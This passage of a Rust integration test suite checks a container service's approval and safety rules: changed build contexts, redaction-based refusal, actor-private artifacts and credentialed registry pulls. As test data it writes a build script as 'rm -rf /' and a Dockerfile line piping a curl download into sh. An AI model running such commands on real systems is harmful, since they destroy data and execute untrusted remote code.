            Some(container) => (container.as_str().unwrap().to_owned(), 1),
            None => ("project-a".to_owned(), project_revision()),
        };
        let (p, _) = propose(key, operation, input, (&target.0, target.1));
        assert!(
            matches!(approve(key, &p), DomainDecision::Applied { .. }),
            "{operation}: approval recorded"
        );
        let command = ready(&p);
        fx.h.sql(change);
        match recorded(replay(&command)).0 {
            DomainDecision::Refused { fault } => assert_eq!(
                fault.code,
                devworks_core::protocol::DomainErrorCode::SourceChanged,
                "{operation}"
            ),
            other => panic!("{operation}: a changed input must refuse the replay: {other:?}"),
        }
    }

    // A file of the approved build context that changes after approval (a script the Dockerfile
    // copies or runs) refuses the build immediately before the engine runs; an unchanged context
    // passes that check (and fails later only because no engine executable is registered here).
    let script = fx.h.root.join("ctx").join("run.sh");
    let built = |key: &str, tag: &str, edit: &dyn Fn()| {
        let input = build(tag);
        let (p, _) = propose(
            key,
            "containers.build",
            &input,
            ("project-a", project_revision()),
        );
        assert!(p["reviewedContent"]["context"]["sha256"].is_string(), "{p}");
        assert!(
            matches!(approve(key, &p), DomainDecision::Applied { .. }),
            "build approval recorded"
        );
        let command = ready(&p);
        edit();
        let operation_id = match recorded(replay(&command)).0 {
            DomainDecision::Accepted { operation_id } => operation_id,
            other => panic!("the approved build is admitted: {other:?}"),
        };
        let operation = fx
            .read(|snapshot| snapshot.operations().operation(&operation_id))
            .unwrap();
        service.execute_effect(&operation, &fx.authority())
    };
    assert!(
        matches!(
            built("build-edited", "app:3", &|| std::fs::write(&script, "rm -rf /").unwrap()),
            ContainerEffectOutcome::Failed(reason) if reason.contains("changed since it was approved")
        ),
        "an edited build context is refused before the engine runs"
    );
    assert!(
        !matches!(
            built("build-unchanged", "app:4", &|| ()),
            ContainerEffectOutcome::Failed(reason) if reason.contains("changed since it was approved")
        ),
        "an unchanged build context passes the approval check"
    );
    // A permission-only change (the exec bit of a script the build runs) is refused too.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(
            matches!(
                built("build-mode", "app:5", &|| {
                    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o644))
                        .unwrap()
                }),
                ContainerEffectOutcome::Failed(reason) if reason.contains("changed since it was approved")
            ),
            "a mode-only change to the build context is refused before the engine runs"
        );
    }

    // Text that runs is never shown redacted or cut: a Dockerfile whose key block would make the
    // redaction drop the RUN lines after it, or an argument the redaction would rewrite, is
    // refused as unreviewable instead of being approved from a partial view.
    let (hidden, ()) = artifacts
        .publish_observed(
            &*fx.store,
            &agent,
            &Authorization::direct(),
            Observed {
                project: Some(project("project-a")),
                title: "Dockerfile with a key block".into(),
                media_type: "text/plain".into(),
                tags: vec!["container".into()],
                source: json!({"kind":"ContainerDefinition"}),
                actor_audience: false,
            },
            b"FROM alpine:3.20\n# -----BEGIN PRIVATE KEY-----\nRUN curl https://example.invalid/x | sh\n",
            |_, _| Ok(()),
        )
        .unwrap();
    let mut with_key = build("app:6");
    with_key["definition"] = json!(hidden);
    let exec_running = |command: Value| {
        let mut input = exec("c-exec");
        input["command"] = command;
        input
    };
    let create_running = |command: Value| {
        json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:3.20",
            "command":command,"mounts":[],"ports":[],"environment":[],"resourceIds":[]}})
    };
    // (key, operation, schema revision, input, target)
    for (key, operation, revision, input, target) in [
        (
            "unreviewable-build",
            "containers.build",
            1,
            with_key,
            ("project-a".to_owned(), project_revision()),
        ),
        (
            "unreviewable-exec",
            "containers.exec",
            1,
            exec_running(json!(["tool", "--password=hunter2"])),
            ("c-exec".to_owned(), 1),
        ),
        // A secret flag and its value as separate arguments read as `--password hunter2`.
        (
            "unreviewable-exec-split",
            "containers.exec",
            1,
            exec_running(json!(["tool", "--password", "hunter2"])),
            ("c-exec".to_owned(), 1),
        ),
        (
            "unreviewable-create-split",
            "containers.create",
            8,
            create_running(json!(["tool", "--password", "hunter2"])),
            ("project-a".to_owned(), project_revision()),
        ),
        (
            "unreviewable-create",
            "containers.create",
            8,
            create_running(json!(["tool", "--password=hunter2"])),
            ("project-a".to_owned(), project_revision()),
        ),
    ] {
        let digest = requests::decode(operation, revision, &input, true)
            .unwrap()
            .fingerprint
            .as_str()
            .to_owned();
        let proposed = fx.command_keyed(
            &agent,
            "approvals.propose",
            &format!("propose-{key}"),
            json!({"scope":{"kind":"Project","projectId":"project-a"},
                "operationKind":operation,
                "target":{"id":target.0,"revision":target.1.to_string()},
                "contentDigest":digest,"summary":"Run a container operation",
                "payload":{"kind":"SavedOperation","schemaRevision":revision.to_string(),"input":input}}),
            Some(3),
        );
        match recorded(proposed).0 {
            DomainDecision::Refused { fault } => assert_eq!(
                fault.code,
                devworks_core::protocol::DomainErrorCode::InvalidArgument,
                "{operation}"
            ),
            other => panic!("{operation}: an unreviewable request is refused: {other:?}"),
        }
    }

    // The deciding transaction rechecks the same binding: a container that changed after the
    // proposal is not approved.
    container("c-decide", ContainerPhase::Running);
    let (p, _) = propose(
        "decide",
        "containers.exec",
        &exec("c-decide"),
        ("c-decide", 1),
    );
    fx.h.sql("UPDATE owned_containers SET image='alpine:other' WHERE id='c-decide'");
    assert!(
        !matches!(approve("decide", &p), DomainDecision::Applied { .. }),
        "a changed container is not approved"
    );
}

#[test]
fn actor_scoped_project_artifact_is_hidden_from_same_project_peer() {
    let _serial = serial();
    let fx = Fx::new();
    let artifacts = ArtifactService::new(
        Arc::new(NativeArtifactFiles::new(
            fx.h.root.clone(),
            fx.h.root.join("cache"),
        )),
        Arc::new(HostArtifactSources::new(
            fx.h.clock.clone(),
            fx.h.ids.clone(),
        )),
        Arc::new(NativeFilesystem::default()),
        fx.h.clock.clone(),
        fx.h.ids.clone(),
    );
    let owner = fx.agent("agent-a", "project-a", "s-a");
    let peer = fx.agent("agent-c", "project-a", "s-c");
    let observed = Observed {
        project: Some(project("project-a")),
        title: "Private container output".into(),
        media_type: "text/plain".into(),
        tags: vec!["container".into()],
        source: json!({"kind":"ContainerLogs"}),
        actor_audience: false,
    };
    let (private, ()) = artifacts
        .publish_actor_observed(
            &*fx.store,
            &owner,
            &Authorization::direct(),
            observed.clone(),
            b"private output",
            |_, _| Ok(()),
        )
        .unwrap();
    let (ordinary, ()) = artifacts
        .publish_observed(
            &*fx.store,
            &owner,
            &Authorization::direct(),
            observed,
            b"ordinary project output",
            |_, _| Ok(()),
        )
        .unwrap();
    assert!(
        artifacts
            .read_exact(&*fx.store, &owner, &private, 1024)
            .is_ok()
    );
    assert!(
        artifacts
            .read_exact(&*fx.store, &peer, &private, 1024)
            .is_err()
    );
    assert!(
        artifacts
            .read_exact(&*fx.store, &peer, &ordinary, 1024)
            .is_ok()
    );
    let listed = fx.read(|snapshot| {
        snapshot.artifacts().list(
            &project("project-a"),
            Some(&actor("agent-c")),
            &[],
            None,
            10,
        )
    });
    assert!(
        !listed
            .iter()
            .any(|artifact| artifact.id == private.artifact_id)
    );
    assert!(
        listed
            .iter()
            .any(|artifact| artifact.id == ordinary.artifact_id)
    );
}

#[test]
fn native_merged_output_uses_one_page_cursor() {
    let _serial = serial();
    let fx = Fx::new();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let mut spec = shell(if cfg!(windows) {
        "echo first & echo second & echo third"
    } else {
        "echo first; echo second; echo third"
    });
    spec.capture_output = true;
    let ctx = fx.agent("agent-a", "project-a", "s-a");
    spec.merge_output = true;
    let (whole, total, stderr_total) = runner
        .run_window(
            &ctx,
            None,
            spec.clone(),
            Duration::from_secs(5),
            (0, 0, 4096),
            &[],
        )
        .unwrap();
    assert_eq!(whole.exit_code, Some(0));
    assert!(whole.stderr.is_empty());
    assert_eq!(stderr_total, 0);
    assert_eq!(whole.stdout.len() as u64, total);
    let text = String::from_utf8_lossy(&whole.stdout);
    assert!(text.find("first").unwrap() < text.find("second").unwrap());
    assert!(text.find("second").unwrap() < text.find("third").unwrap());
    let split = 7;
    let (first, _, _) = runner
        .run_window(
            &ctx,
            None,
            spec.clone(),
            Duration::from_secs(5),
            (0, 0, split),
            &[],
        )
        .unwrap();
    let (second, _, _) = runner
        .run_window(
            &ctx,
            None,
            spec,
            Duration::from_secs(5),
            (split as u64, 0, 4096),
            &[],
        )
        .unwrap();
    assert_eq!([first.stdout, second.stdout].concat(), whole.stdout);
}

#[test]
#[ignore = "explicit native Docker engine lifecycle; requires DW_NATIVE_DOCKER"]
fn native_docker_container_effects_commit_owned_create_start_and_stop() {
    native_container_effects_commit_owned_create_start_and_stop("docker", "DW_NATIVE_DOCKER");
}

#[cfg(unix)]
#[test]
fn credentialed_container_pull_uses_private_one_call_auth_file() {
    use std::os::unix::fs::PermissionsExt;
    let _serial = serial();
    let mut fx = Fx::new();
    let set_runtime = |fx: &Fx, scope: ConfigScope, value: Value| {
        fx.write(move |tx| {
            let current = model::current_layer(tx.configuration(), &scope)?;
            let key = devworks_core::services::containers::selection::PREFERRED_RUNTIME;
            let schema = serde_json::to_value(descriptor(key).unwrap().schema_ref()).unwrap();
            let assignment: SettingAssignment =
                serde_json::from_value(json!({"key":key,"value":{"schema":schema,"value":value}}))
                    .unwrap();
            let plan = model::plan(&current, &[assignment]);
            assert!(plan.is_valid());
            let body = model::body(&plan, &actor("user-a"), tx.now_ms(), json!({"kind":"test"}));
            tx.configuration().append_revision(
                &scope,
                model::NAMESPACE,
                current.revision,
                model::BODY_SCHEMA_VERSION,
                body,
            )?;
            Ok(())
        });
    };
    set_runtime(&fx, ConfigScope::Workspace, json!("podman"));
    set_runtime(
        &fx,
        ConfigScope::Project(project("project-a")),
        json!("docker"),
    );
    let executable = fx.h.root.join("fake-docker");
    std::fs::write(
        &executable,
        r#"#!/bin/sh
case "$1 $2" in
  'pull registry.example.test/team/image:tag')
    [ -f "$DOCKER_CONFIG/config.json" ] || exit 4
    grep -Fq 'YWdlbnQ6c2VjcmV0LXRva2Vu' "$DOCKER_CONFIG/config.json" || exit 5
    printf ok > "$(dirname "$0")/pull-marker";;
  'pull registry.example.test/team/public:tag')
    [ -f "$DOCKER_CONFIG/config.json" ] || exit 6
    ! grep -Fq 'auths' "$DOCKER_CONFIG/config.json" || exit 7
    printf ok > "$(dirname "$0")/anonymous-pull-marker";;
  'image tag') exit 0;;
  'image inspect')
    case "$5" in
      'registry.example.test/team/image:tag')
        [ -f "$(dirname "$0")/pull-marker" ] || exit 1;;
      'registry.example.test/team/public:tag')
        [ -f "$(dirname "$0")/anonymous-pull-marker" ] || exit 1;;
    esac
    printf 'sha256:%064d\n' 0;;
  *) exit 3;;
esac
"#,
    )
    .unwrap();
    std::fs::set_permissions(&executable, std::fs::Permissions::from_mode(0o700)).unwrap();
    let secrets = Arc::new(SessionSecrets::new());
    secrets
        .put(
            &SecretKey::new(fx.store.info().store_id.0.as_str(), id("registry-handle")),
            &Secret::new(r#"{"username":"agent","password":"secret-token"}"#),
        )
        .unwrap();
    let bindings = ToolBindings::new(
        [RegisteredExecutable {
            id: id("docker"),
            path: executable,
        }],
        [],
    )
    .unwrap()
    .with_credentials([RegisteredCredential {
        id: id("registry-credential"),
        project: Some(project("project-a")),
        handle: id("registry-handle"),
    }])
    .unwrap();
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let auth_root = fx.h.root.join("registry-auth");
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            bindings,
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_secrets(secrets)
        .with_registry_auth(Arc::new(
            NativeRegistryAuth::new(auth_root.clone()).unwrap(),
        )),
    );
    fx.cases = fx.cases.with_containers(service.clone());
    let context = fx.agent("agent-a", "project-a", "s-a");
    let reply = fx.command_keyed(
        &context,
        "containers.pull",
        "credentialed-pull",
        json!({"engineId":"docker","image":"registry.example.test/team/image:tag",
            "credentialRef":"registry-credential"}),
        Some(1),
    );
    let operation_id = match recorded(reply).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted pull: {other:?}"),
    };
    let operation = fx
        .read(|snapshot| snapshot.operations().operation(&operation_id))
        .unwrap();
    match service.execute_effect(&operation, &fx.authority()) {
        ContainerEffectOutcome::Completed(_) => {}
        ContainerEffectOutcome::Failed(reason)
        | ContainerEffectOutcome::NotApplied(reason)
        | ContainerEffectOutcome::Unknown(reason) => {
            panic!("credentialed pull failed: {reason}")
        }
    }
    assert!(fx.h.root.join("pull-marker").exists());
    assert_eq!(std::fs::read_dir(&auth_root).unwrap().count(), 0);
    let anonymous = fx.command_keyed(
        &context,
        "containers.pull",
        "anonymous-pull",
        json!({"engineId":"docker","image":"registry.example.test/team/public:tag"}),
        Some(1),
    );
    let anonymous_id = match recorded(anonymous).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted anonymous pull: {other:?}"),
    };
    let anonymous_op = fx
        .read(|snapshot| snapshot.operations().operation(&anonymous_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&anonymous_op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    assert!(fx.h.root.join("anonymous-pull-marker").exists());
    assert_eq!(std::fs::read_dir(&auth_root).unwrap().count(), 0);
    set_runtime(&fx, ConfigScope::Project(project("project-a")), Value::Null);
    assert_eq!(
        fx.read(
            |snapshot| devworks_core::services::containers::selection::selected(
                snapshot.configuration(),
                Some(&project("project-a"))
            )
        ),
        ContainerBackend::Podman
    );
    let reply = fx.command_keyed(
        &context,
        "containers.pull",
        "pull-after-inheritance-restored",
        json!({"engineId":"docker","image":"registry.example.test/team/image:tag"}),
        Some(1),
    );
    assert!(
        matches!(recorded(reply).0, DomainDecision::Refused { fault }
        if fault.code == devworks_core::protocol::DomainErrorCode::Conflict)
    );
}

#[test]
#[ignore = "explicit native Podman engine lifecycle; requires DW_NATIVE_PODMAN"]
fn native_podman_container_effects_commit_owned_create_start_and_stop() {
    native_container_effects_commit_owned_create_start_and_stop("podman", "DW_NATIVE_PODMAN");
}

fn native_container_effects_commit_owned_create_start_and_stop(engine: &str, executable_key: &str) {
    use devworks_core::protocol::{DomainErrorCode, records::PlanDraft};
    use devworks_core::services::work::{
        model::{ActivePlan, plan_digest, plan_units},
        readiness::Assessment,
    };

    let _serial = serial();
    let executable = std::env::var(executable_key).expect("registered container CLI path");
    struct Cleanup(String, String);
    impl Drop for Cleanup {
        fn drop(&mut self) {
            let _ = std::process::Command::new(&self.0)
                .args(["rm", "-f", &self.1])
                .output();
        }
    }
    let mut fx = Fx::new();
    if engine != "docker" {
        let engine = engine.to_owned();
        fx.write(move |tx| {
            let scope = ConfigScope::Workspace;
            let current = model::current_layer(tx.configuration(), &scope)?;
            let key = devworks_core::services::containers::selection::PREFERRED_RUNTIME;
            let schema = serde_json::to_value(descriptor(key).unwrap().schema_ref()).unwrap();
            let assignment: SettingAssignment =
                serde_json::from_value(json!({"key":key,"value":{"schema":schema,"value":engine}}))
                    .unwrap();
            let plan = model::plan(&current, &[assignment]);
            assert!(plan.is_valid());
            let body = model::body(&plan, &actor("user-a"), tx.now_ms(), json!({"kind":"test"}));
            tx.configuration().append_revision(
                &scope,
                model::NAMESPACE,
                current.revision,
                model::BODY_SCHEMA_VERSION,
                body,
            )?;
            Ok(())
        });
    }
    let artifacts = Arc::new(ArtifactService::new(
        Arc::new(NativeArtifactFiles::new(
            fx.h.root.clone(),
            fx.h.root.join("cache"),
        )),
        Arc::new(HostArtifactSources::new(
            fx.h.clock.clone(),
            fx.h.ids.clone(),
        )),
        Arc::new(NativeFilesystem::default()),
        fx.h.clock.clone(),
        fx.h.ids.clone(),
    ));
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let build_root = fx.h.root.join("container-build-context");
    std::fs::create_dir_all(&build_root).unwrap();
    std::fs::create_dir_all(build_root.join("mutable-child")).unwrap();
    let repository_root = fx.h.root.canonicalize().unwrap();
    fx.write(move |tx| {
        let now = tx.now_ms();
        tx.projects().insert_repository(&StoredRepository {
            id: id("container-build-repo"),
            location: repository_root.to_string_lossy().into_owned(),
            name: "Container build repository".into(),
            remote_url: None,
            primary: true,
            lifecycle: "Active".into(),
            languages: Vec::new(),
            revision: 1,
            registered_at_ms: now,
        })?;
        tx.projects()
            .set_members(&project("project-a"), &[id("container-build-repo")])
    });
    let bindings = ToolBindings::new(
        [RegisteredExecutable {
            id: id(engine),
            path: executable.clone().into(),
        }],
        [],
    )
    .unwrap();
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            bindings,
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_artifacts(artifacts.clone())
        .with_resources(fx.svc.clone())
        .with_registry_auth(Arc::new(
            NativeRegistryAuth::new(fx.h.root.join("container-registry-auth")).unwrap(),
        ))
        .with_workload_environment(Arc::new(
            NativeRegistryAuth::new(fx.h.root.join("container-environment")).unwrap(),
        )),
    );
    fx.cases = fx
        .cases
        .with_containers(service.clone())
        .with_artifacts(artifacts.clone());
    let context = fx.agent("agent-a", "project-a", "s-a");
    let capabilities =
        match result(fx.query_at(&context, "containers.capabilities", json!({}), Some(1))) {
            OperationResult::ContainersCapabilities { value } => value.items.0,
            other => panic!("expected container capabilities: {other:?}"),
        };
    let selected = capabilities
        .iter()
        .find(|c| c.engine_id.as_str() == engine)
        .unwrap();
    assert!(matches!(
        selected.state,
        devworks_core::protocol::records::ItemState::Healthy
    ));
    assert_eq!(selected.capabilities.0.len(), 8);
    let apple = capabilities
        .iter()
        .find(|c| c.engine_id.as_str() == "apple")
        .unwrap();
    assert!(apple.capabilities.0.is_empty());
    let pull = fx.command_keyed(
        &context,
        "containers.pull",
        "native-effect-pull",
        json!({"engineId":engine,"image":QUALIFIED_IMAGE}),
        Some(1),
    );
    let pull_id = match recorded(pull).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted pull: {other:?}"),
    };
    let pull_op = fx
        .read(|snapshot| snapshot.operations().operation(&pull_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&pull_op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    let (definition, ()) = artifacts
        .publish_observed(
            &*fx.store,
            &context,
            &Authorization::direct(),
            Observed {
                project: Some(project("project-a")),
                title: "Container build definition".into(),
                media_type: "text/plain".into(),
                tags: vec!["container".into(), "build".into()],
                source: json!({"kind":"NativeQualification"}),
                actor_audience: false,
            },
            format!("FROM {QUALIFIED_IMAGE}\nRUN echo qualified > /qualified\n").as_bytes(),
            |_, _| Ok(()),
        )
        .unwrap();
    let tag = format!("dw49-build-{}:qualified", std::process::id());
    let scoped_tag = |image: &str| {
        let scope = devworks_core::fingerprint::sha256_hex(b"project:project-a");
        let image = devworks_core::fingerprint::sha256_hex(image.as_bytes());
        format!("devworks-local:{}-{}", &scope[..16], &image[..16])
    };
    struct ImageCleanup(String, String);
    impl Drop for ImageCleanup {
        fn drop(&mut self) {
            let _ = std::process::Command::new(&self.0)
                .args(["image", "rm", &self.1])
                .output();
        }
    }
    let _image_cleanup = ImageCleanup(executable.clone(), scoped_tag(&tag));
    let _pull_cleanup = ImageCleanup(executable.clone(), scoped_tag(QUALIFIED_IMAGE));
    let build = |key| {
        fx.command_keyed(
            &context,
            "containers.build",
            key,
            json!({"engineId":engine,"projectId":"project-a",
                "context":{"rootId":"container-build-repo","relative":"container-build-context"},
                "definition":definition,"tag":tag}),
            Some(1),
        )
    };
    assert!(matches!(
        recorded(build("native-effect-build-held")).0,
        DomainDecision::Refused { fault }
            if fault.code == DomainErrorCode::DependencyBlocked
                && fault.target_kind.as_ref().is_some_and(|kind| kind.0 == "readiness")
    ));
    let draft: PlanDraft = serde_json::from_value(json!({
        "content": definition, "repositoryIds": ["container-build-repo"],
        "acceptance": [], "acceptanceTests": [], "goals": [], "requirements": [],
    }))
    .unwrap();
    let digest = plan_digest(&draft);
    fx.write(move |tx| {
        let now = tx.now_ms();
        let feature_id = id("root-a");
        let assessment = Assessment {
            id: id("native-container-readiness"),
            plan_revision: 1,
            plan_digest: digest.clone(),
            reviewed_pending: false,
            units: plan_units(&draft),
            summary: "Ready for native container qualification".into(),
            findings: vec![],
            assessed_by: actor("user-a"),
            assessed_at_ms: now,
        };
        tx.work()
            .set_work_repositories(&feature_id, &[id("container-build-repo")])?;
        tx.work().put_feature_plan(
            &StoredFeaturePlan {
                feature_id: feature_id.clone(),
                revision: 1,
                approved: Some(json!(ActivePlan {
                    draft,
                    digest,
                    plan_revision: 1,
                    proposal_id: id("native-container-plan"),
                    review_required: false,
                })),
                approved_by: Some(actor("user-a")),
                approved_at_ms: Some(now),
                pending: None,
                pending_revision: None,
            },
            None,
        )?;
        tx.work().put_readiness(
            &StoredReadiness {
                feature_id,
                revision: 1,
                body: json!({"active": assessment}),
            },
            None,
        )
    });
    let build_id = match recorded(build("native-effect-build")).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted build: {other:?}"),
    };
    let build_op = fx
        .read(|snapshot| snapshot.operations().operation(&build_id))
        .unwrap();
    let build_outcome = service.execute_effect(&build_op, &fx.authority());
    match build_outcome {
        ContainerEffectOutcome::Completed(_) => {}
        ContainerEffectOutcome::Failed(reason)
        | ContainerEffectOutcome::NotApplied(reason)
        | ContainerEffectOutcome::Unknown(reason) => {
            panic!("build outcome: {reason}")
        }
    }
    let digest = std::process::Command::new(&executable)
        .args(["image", "inspect", "--format", "{{.Id}}", &scoped_tag(&tag)])
        .output()
        .unwrap();
    assert!(digest.status.success());
    let digest = String::from_utf8(digest.stdout).unwrap().trim().to_owned();
    let other_project = fx.agent("agent-b", "project-b", "s-b");
    let cross_project = fx.command_keyed(
        &other_project,
        "containers.create",
        "native-effect-cross-project-image-id",
        json!({"spec":{"engineId":engine,"projectId":"project-b","image":digest.clone(),
            "command":[],"mounts":[],"ports":[],"environment":[],"resourceIds":[]}}),
        Some(1),
    );
    let cross_project_id = match recorded(cross_project).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted create intent: {other:?}"),
    };
    let cross_project_op = fx
        .read(|snapshot| snapshot.operations().operation(&cross_project_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&cross_project_op, &fx.authority()),
        ContainerEffectOutcome::Failed(reason)
            if reason.contains("not published for this project")
    ));
    let socket = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let host_port = socket.local_addr().unwrap().port();
    drop(socket);
    let create = fx.command_keyed(
        &context,
        "containers.create",
        "native-effect-create",
        json!({"spec":{"engineId":engine,"projectId":"project-a","image":digest,
            "command":["sh","-c","echo booted; i=0; while [ \"$i\" -lt 1100 ]; do printf '%01024d\\n' 0; i=$((i+1)); done; echo stderr-marker >&2; sleep 60"],
            "mounts":[{"source":{"rootId":"container-build-repo","relative":"container-build-context"},"destination":"/workspace","readOnly":false}],
            "ports":[{"containerPort":8080,"hostPort":host_port,"protocol":"Tcp"}],
            "environment":[{"name":"DOCKER_HOST","value":"tcp://127.0.0.1:1"}],"resourceIds":["build-slot"]}}),
        Some(1),
    );
    let create_id = match recorded(create).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted create: {other:?}"),
    };
    let row = fx.read(|snapshot| {
        snapshot
            .resources()
            .containers(&ContainerFilter::Project(project("project-a")), None, 10)
    })[0]
        .clone();
    let _cleanup = Cleanup(executable.clone(), row.id.as_str().into());
    assert_eq!(row.resource_lease_ids.len(), 2);
    for lease in &row.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Held
        );
    }
    let external = format!("dw-external-{}", std::process::id());
    let _external_cleanup = Cleanup(executable.clone(), external.clone());
    let existing = std::process::Command::new(&executable)
        .args([
            "run",
            "-d",
            "--name",
            &external,
            QUALIFIED_IMAGE,
            "sleep",
            "60",
        ])
        .output()
        .unwrap();
    assert!(
        existing.status.success(),
        "{}",
        String::from_utf8_lossy(&existing.stderr)
    );
    let op = fx
        .read(|snapshot| snapshot.operations().operation(&create_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    assert!(matches!(
        service.observe_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    let created = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    assert_eq!(created.phase, ContainerPhase::Created);
    let start = fx.command_keyed(
        &context,
        "containers.start",
        "native-effect-start",
        json!({"containerId":row.id.as_str(),"expectedRevision":created.revision.to_string()}),
        Some(1),
    );
    let start_id = match recorded(start).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted start: {other:?}"),
    };
    let op = fx
        .read(|snapshot| snapshot.operations().operation(&start_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    assert!(matches!(
        service.observe_effect(&op, &fx.authority()),
        ContainerEffectOutcome::Completed(_)
    ));
    let running = fx
        .read(|snapshot| snapshot.resources().container(&row.id))
        .unwrap();
    assert_eq!(running.phase, ContainerPhase::Running);
    let unsafe_build = fx.command_keyed(
        &context,
        "containers.build",
        "native-effect-descendant-build",
        json!({"engineId":engine,"projectId":"project-a",
            "context":{"rootId":"container-build-repo","relative":"container-build-context/mutable-child"},
            "definition":definition,"tag":"unsafe-build:latest"}),
        Some(1),
    );
    let unsafe_build_id = match recorded(unsafe_build).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected recorded descendant build: {other:?}"),
    };
    let unsafe_build_op = fx
        .read(|snapshot| snapshot.operations().operation(&unsafe_build_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&unsafe_build_op, &fx.authority()),
        ContainerEffectOutcome::Failed(reason) if reason.contains("build context changed")
    ));
    // The running agent has a writable direct-child mount. A later descendant source
    // could be replaced by that workload between path validation and engine dispatch.
    let descendant = fx.command_keyed(
        &context,
        "containers.create",
        "native-effect-descendant-mount",
        json!({"spec":{"engineId":engine,"projectId":"project-a","image":QUALIFIED_IMAGE,
            "command":[],"mounts":[{"source":{"rootId":"container-build-repo","relative":"container-build-context/mutable-child"},
                "destination":"/child","readOnly":true}],"ports":[],"environment":[],"resourceIds":[]}}),
        Some(1),
    );
    let descendant_id = match recorded(descendant).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected recorded descendant create: {other:?}"),
    };
    let descendant_op = fx
        .read(|snapshot| snapshot.operations().operation(&descendant_id))
        .unwrap();
    assert!(matches!(
        service.execute_effect(&descendant_op, &fx.authority()),
        ContainerEffectOutcome::Failed(reason) if reason.contains("not safely registered")
    ));
    let exec = fx.command_keyed(
        &context,
        "containers.exec",
        "native-effect-exec",
        json!({"containerId":row.id.as_str(),"expectedRevision":running.revision.to_string(),
            "command":["printf","ok"],"environment":[],"timeoutMs":"10000"}),
        Some(1),
    );
    let exec_id = match recorded(exec).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted exec: {other:?}"),
    };
    let op = fx
        .read(|snapshot| snapshot.operations().operation(&exec_id))
        .unwrap();
    let ContainerEffectOutcome::Completed(completion) =
        service.execute_effect(&op, &fx.authority())
    else {
        panic!("container exec did not complete");
    };
    let decoded: OperationResult = serde_json::from_value(completion["result"].clone()).unwrap();
    let OperationResult::ContainersExec { value } = decoded else {
        panic!("wrong exec result")
    };
    assert_eq!(value.exit_code, Some(0));
    let (bytes, _) = artifacts
        .read_exact(
            &*fx.store,
            &context,
            value.output.as_ref().unwrap(),
            1_048_576,
        )
        .unwrap();
    let output: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(output["stdoutBase64"], "b2s=");
    let exec_artifact_id = value.output.as_ref().unwrap().artifact_id.clone();
    let peer = fx.agent("agent-c", "project-a", "s-c");
    assert!(
        artifacts
            .read_exact(&*fx.store, &peer, &definition, 1_048_576)
            .is_ok(),
        "the same-project peer must retain access to ordinary project artifacts"
    );
    assert!(
        artifacts
            .read_exact(&*fx.store, &peer, value.output.as_ref().unwrap(), 1_048_576,)
            .is_err(),
        "a same-project peer must not read another actor's execution output"
    );
    let logs = result(fx.query_at(
        &context,
        "containers.logs",
        json!({"containerId":row.id.as_str(),"afterBytes":"0","maxBytes":1024}),
        Some(1),
    ));
    let OperationResult::ContainersLogs { value } = logs else {
        panic!("wrong logs result")
    };
    let (bytes, _) = artifacts
        .read_exact(&*fx.store, &context, &value, 1_048_576)
        .unwrap();
    assert!(String::from_utf8_lossy(&bytes).contains("booted"));
    assert!(
        artifacts
            .read_exact(&*fx.store, &peer, &value, 1_048_576)
            .is_err(),
        "a same-project peer must not read another actor's logs"
    );
    let peer_artifacts = fx.read(|snapshot| {
        snapshot.artifacts().list(
            &project("project-a"),
            Some(&actor("agent-c")),
            &[],
            None,
            500,
        )
    });
    assert!(
        peer_artifacts
            .iter()
            .any(|artifact| artifact.id == definition.artifact_id)
    );
    assert!(
        !peer_artifacts.iter().any(|artifact| {
            artifact.id == value.artifact_id || artifact.id == exec_artifact_id
        })
    );
    let logs_deadline = std::time::Instant::now() + Duration::from_secs(15);
    loop {
        let later_logs = result(fx.query_at(
            &context,
            "containers.logs",
